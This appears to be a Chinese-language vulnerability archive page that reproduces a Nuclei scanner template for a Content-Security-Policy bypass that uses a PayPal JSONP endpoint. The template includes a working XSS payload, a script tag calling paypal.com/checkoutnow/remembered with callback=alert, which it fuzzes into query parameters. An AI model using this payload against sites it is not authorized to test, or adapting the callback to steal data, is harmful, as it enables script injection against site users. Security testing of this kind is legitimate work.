---
title: 'paypal-api-csp-bypass: Content-Security-Policy Bypass - PayPal API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: PayPal API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/paypal-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/e-VxMl7BBuFDS9C6xNJSO8_dhvr_VmuoTrLVTb-cJ6124P-7sE7yWQ-FLH_lFXHPMuSjuTihB4yB7B_7EgZgQrOR_utocpSwl1bvs_4KFSzr72vFkQ
references:
- https://stackoverflow.com/questions/77606343/paypal-api-csp-preventing-sdk-from-loading
- https://developer.paypal.com/sdk/js/best-practices/
- https://portswigger.net/research/bypassing-csp-with-policy-injection
- https://www.securityweek.com/paypal-mobile-api-flaw-allows-security-feature-bypass/
- https://hackerone.com/reports/799881
- https://github.com/braintree/braintree-web-drop-in/issues/442
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://developer.paypal.com/api/rest/reference/info-security-guidelines/
---

# paypal-api-csp-bypass: Content-Security-Policy Bypass - PayPal API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/e-VxMl7BBuFDS9C6xNJSO8_dhvr_VmuoTrLVTb-cJ6124P-7sE7yWQ-FLH_lFXHPMuSjuTihB4yB7B_7EgZgQrOR_utocpSwl1bvs_4KFSzr72vFkQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：PayPal API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: paypal-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - PayPal API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,paypal-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "paypal.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: paypal_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <script src="https://www.paypal.com/checkoutnow/remembered?callback=alert"></script>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "paypal_api_csp_xss == true"
# digest: 4a0a004730450220583780ebfa821b15ae39efdc23eb79aad11b232f2bed32b52cdfafca93229410022100ba3ef945a308a318d556ac09bd0b1d0d33c9200bd5c3bb121fb9b31389e4be3f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_paypal-api-csp-bypass-content-security-policy-bypass-paypal-api.yaml`](../../pocs/2025/2025_paypal-api-csp-bypass-content-security-policy-bypass-paypal-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/paypal-api-csp-bypass.yaml
- https://stackoverflow.com/questions/77606343/paypal-api-csp-preventing-sdk-from-loading
- https://developer.paypal.com/sdk/js/best-practices/
- https://portswigger.net/research/bypassing-csp-with-policy-injection
- https://www.securityweek.com/paypal-mobile-api-flaw-allows-security-feature-bypass/
- https://hackerone.com/reports/799881
- https://github.com/braintree/braintree-web-drop-in/issues/442
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://developer.paypal.com/api/rest/reference/info-security-guidelines/
